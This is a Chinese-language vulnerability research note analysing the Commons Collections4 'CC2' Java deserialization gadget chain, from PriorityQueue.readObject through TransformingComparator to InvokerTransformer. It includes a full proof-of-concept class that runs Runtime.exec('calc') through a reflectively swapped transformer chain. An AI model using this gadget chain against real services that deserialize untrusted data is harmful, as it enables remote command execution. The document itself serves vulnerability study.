---
title: "cc2"
slug: nqm2g2ga7aplry10
doc_id: 260487812
category: "漏洞研究"
path: "漏洞研究 / 组件 / cc链"
created: 2026-03-10 07:37
updated: 2026-03-27 05:56
words: 4317
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/nqm2g2ga7aplry10
---
# 依赖
```java
        <dependency>
            <groupId>org.apache.commons</groupId>
            <artifactId>commons-collections4</artifactId>
             <version>4.0</version>
        </dependency>
```

# 利用链分析
cc2使用的是<font style="color:rgb(77, 77, 77);">commons-collections4 这个依赖，通过 PriorityQueue 做为入口点，TransformingComparator 作为跳板去触发利用链。</font>

## <font style="color:rgb(77, 77, 77);">TransformingComparator</font>
<font style="color:#080808;background-color:#ffffff;">TransformingComparator#compare方法调用了transformer方法，触发了调用链</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773130939372-23b7ab67-d07b-450b-9731-edb2f5eaf475.png)

## <font style="color:rgb(77, 77, 77);">PriorityQueue</font>
```java
    private void readObject(java.io.ObjectInputStream s)
        throws java.io.IOException, ClassNotFoundException {
        // Read in size, and any hidden stuff
        s.defaultReadObject();

        // Read in (and discard) array length
        s.readInt();

        queue = new Object[size];

        // Read in all elements.
        for (int i = 0; i < size; i++)
            queue[i] = s.readObject();

        // Elements are guaranteed to be in "proper order", but the
        // spec has never explained what that might be.
        heapify();
    }
```

PriorityQueue（优先队列）在 Java 中的底层实现是一个**二叉堆（小顶堆/大顶堆）**。它的特性是：每次向队列中添加元素（add），或者从中取出元素时，它都需要对元素进行**排序**，以维持堆的结构。

<font style="color:rgb(77, 77, 77);">在对数据进行调整的时候会对数据进行比较，将较小的数排列在前面。而在对数据进行比较的时候就会调用到compare 方法，从而让PriorityQueue 类和TransformingComparator产生联系。</font>

```java
    private void heapify() {
        for (int i = (size >>> 1) - 1; i >= 0; i--)
            siftDown(i, (E) queue[i]);
    }
```

<font style="color:rgb(77, 77, 77);">在 heapify 方法中，采用将数向后移动的方式来对数据进行调整。</font>

```plain
    private void siftDown(int k, E x) {
        if (comparator != null)
            siftDownUsingComparator(k, x);
        else
            siftDownComparable(k, x);
    }
```

<font style="color:rgb(77, 77, 77);">在后移之前会判断，判断是否有比较器 (compar)，如果有的话则调用if 中的方法，否则调用 else 中的方法。这里直接看if的方法，因为只有当有比较器的时候才会调用比较器中的方法来比较两个数</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773131542050-a744b127-ed35-4b50-967f-26d002b60f5f.png)

<font style="color:rgb(77, 77, 77);">可以看见，if 中的方法，调用了比较器中的比较方法去对两个数进行比较。就是这一步操作，让作为入口点的 PriorityQueue 类可以于作为跳板的TransformingComparator 类结合起来使用。</font>

<font style="color:rgb(77, 77, 77);"></font>

# <font style="color:rgb(77, 77, 77);">POC</font>
```plain
import org.apache.commons.collections4.*;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

public class TestCc2 {

    public static void main(String[] args) throws  Exception {

        //恶意数组
        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", null}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, null}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}
                )
        };

        //无害数组
        Transformer[] transformers1 = new Transformer[]{};
        //无害调用链
        ChainedTransformer chainedTransformer = new ChainedTransformer<>(transformers1);

        //为了防止在本地反序列化时触发恶意代码，需要在执行add方法 调用compare 方法进行比较的时候使用无害的数组
        PriorityQueue priorityQueue = new PriorityQueue<>(new TransformingComparator<>(chainedTransformer));
        //需要保证有两个元素，才能通过heapify方法的if判断
        priorityQueue.add(1);
        priorityQueue.add(2);

        //通过反射将无害数组改为恶意数组
        Field field = chainedTransformer.getClass().getDeclaredField("iTransformers");
        field.setAccessible(true);
        field.set(chainedTransformer, transformers);

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(priorityQueue);
        os.flush();
        os.close();

        byte[] bytes = bos.toByteArray();

        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(bytes));
        ois.readObject();


    }



}
```

<font style="color:rgb(77, 77, 77);"></font>

# 流程分析
通过TransformingComparator.compare()去触发transformers链

PriorityQueue的siftDownUsingComparator方法调用了compare方法

PriorityQueue.siftDown()调用了siftDownUsingComparator()

需要使comparator不为null，给comparator赋值为TransformingComparator实例

PriorityQueue.heapify()调用了priorityQueue.siftDown()

需要确保queue数组中有两个值，如果只有一个值就并不会进入循环从而执行siftDown方法，执行add方法添加任意可序列化的值即可

PriorityQueue.readObject()调用了PriorityQueue.heapify()

注意：构造阶段时需要让TransformingComparator的transformer值指向一个无害transformer数组，因为add方法也会导致Transformers链被触发，在执行add方法后再通过反射去修改transformer的值，指向恶意Transformer数组

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774589529823-3209cc22-e32f-410b-9179-5addc87c3c53.png)
